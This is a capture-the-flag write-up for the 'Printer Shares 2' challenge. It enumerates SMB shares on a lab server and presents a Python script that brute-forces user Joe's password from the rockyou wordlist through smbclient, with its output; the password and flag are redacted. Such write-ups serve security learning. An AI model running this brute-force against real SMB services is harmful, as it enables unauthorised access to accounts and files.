# Printer Shares 2 #

## Overview ##

Difficulty: Hard

Category: [General Skills](../)

Tags: `#generalskills #smb #shares #bruteforce #rockyou`

## Description ##

A Secure Printer is now in use. I’m confident no one can leak the message again... or can you?

## Approach ##

As with [Printer Shares](../Printer%20Shares/Printer%20Shares) and [Printer Shares 3](../Printer%20Shares%203/Printer%20Shares%203) after connecting to the challenge server we list the SMB shares available:

    $ nc -vz xebec.cylabacademy.net 31496
    Connection to xebec.cylabacademy.net (77.113.98.131) 31496 port [tcp/*] succeeded!
 
    $ smbclient -L //xebec.cylabacademy.net -p 31496 -N
    
    	Sharename       Type      Comment
    	---------       ----      -------
    	shares          Disk      Public Share With Guests
    	secure-shares   Disk      Printer for internal usage only
    	IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
    SMB1 disabled -- no workgroup available

Again we have the public `shares` that we can list the contents of :

    $ smbclient //xebec.cylabacademy.net/shares -p 31496 -N -c 'ls'
      .                                   D        0  Wed Sep 23 10:29:21 2026
      ..                                  D        0  Wed Sep 23 10:29:21 2026
      content.txt                         N     1107  Wed Sep 23 10:29:21 2026
      kafka.txt                           N     1080  Wed Sep 23 10:29:21 2026
      notification.txt                    N      260  Wed Sep 23 10:29:21 2026
    
    		65536 blocks of size 1024. 57232 blocks available

Fetching the three files by replacing `ls` command with the `get <filename>` command, we can inspect their contents. `content.txt` and `kafka.txt` do not really contain anything of importance it seems (placeholder lorem ipsum style text), however `notification.txt` contains the following:

    $ cat notification.txt 
    Hi Joe,
    
    We’ve identified a vulnerability in this printer. Until the issue is resolved, please use an alternative printer.
    
    If you have never logged into the printer before, please note that the default password is currently in use.
    
    Best,
    The Operator Team

We do have some personal information leaked, a first name `Joe`, so the only thing we can do is assume this forms the username for credentials to access the secured share.

Without a password to accompany the suspected username, we can try a brute force attack using a dictionary of common weak passwords, for this I used the [`rockyou.txt`](https://weakpass.com/wordlists/rockyou.txt) password list.

To automate the brute force attack, I created a quick Python script to iterate through the `rockyou.txt` attempting to list the contents of the `secure-shares` share with credentials `Joe%<current-password-from-rockyou>`.

    #!/usr/bin/env python3
    
    import subprocess
    import sys
    
    # take the challenge server address as an argument
    if len(sys.argv) < 3:
      print("Usage: python pwn-ps2.py <challenge-server-hostname> <port>")
      sys.exit(1)
    
    # construct the share address using the provided challenge server URL
    share = "//" + sys.argv[1] + "/secure-shares"
    port = sys.argv[2]
    
    with open("rockyou.txt", "r") as passwords_file:
      # iterate through each password of the `rockyou` password list until we
      # either run out of passwords or we successfully list the contents of the
      # secured share
      while password := passwords_file.readline().strip():
        credentials = "Joe%" + password
        print("Trying '" + password + "' for user Joe ...");
        # Run the `smbclient` command and its arguments as a list in the form:
        #   smbclient <share-address> -p <share-port> -U <username>%<password> -c 'ls'
        # using the process exit status code to determine if the listing was successful
        result = subprocess.run(["smbclient", share, "-p", port, "-U", credentials, "-c", "'ls'"])
        if result.returncode == 0:
          break;
    
      passwords_file.close()

Which produced the output :

    $ ./pwn-ps2.py xebec.cylabacademy.net 31496
    Trying '123456' for user Joe ...
    session setup failed: NT_STATUS_LOGON_FAILURE
    Trying '12345' for user Joe ...
    session setup failed: NT_STATUS_LOGON_FAILURE
    Trying '123456789' for user Joe ...
    session setup failed: NT_STATUS_LOGON_FAILURE
    Trying 'password' for user Joe ...
    session setup failed: NT_STATUS_LOGON_FAILURE
    Trying 'iloveyou' for user Joe ...
    session setup failed: NT_STATUS_LOGON_FAILURE
    Trying 'princess' for user Joe ...
    session setup failed: NT_STATUS_LOGON_FAILURE
    .
    .
    (snip)
    .
    .
    Trying '{...........redacted.............}' for user Joe ...
    'ls': command not found

Seems there is a problem with the script with the `ls` SMB command not being found, but notice we did not get `NT_STATUS_LOGON_FAILURE`, hence we have found the password and confirmed the username (password has been redacted for the purposes of this write-up). I didn't bother trying to work out what went wrong with the command invocation and `ls` not being found as the main work has been done in discovering the password.

## Solution ##

So trying the `ls` command manually with the discovered credentials shows the contents of the `secure-shares` and our flag file to fetch:

    $ smbclient //xebec.cylabacademy.net/secure-shares -p 31496 -U Joe%{...........redacted.............} -c 'ls'
      .                                   D        0  Wed Sep 23 16:05:39 2026
      ..                                  D        0  Wed Sep 23 16:05:39 2026
      flag.txt                            N       44  Wed Sep 23 16:05:39 2026
    
    		65536 blocks of size 1024. 59612 blocks available
    
    $ smbclient //xebec.cylabacademy.net/secure-shares -p 31496 -U Joe%{...........redacted.............} -c 'get flag.txt'
    getting file \flag.txt of size 44 as flag.txt (0.0 KiloBytes/sec) (average 0.0 KiloBytes/sec)

    $ cat flag.txt
    academy{...........redacted.............}

Where the actual flag value has been redacted for the purposes of this write up.

(Having missed the picoCTF-2026 event, I'm still slowly working my way through the challenges in my own time - by this time picoCTF has moved its new CyLab Security Academy home)
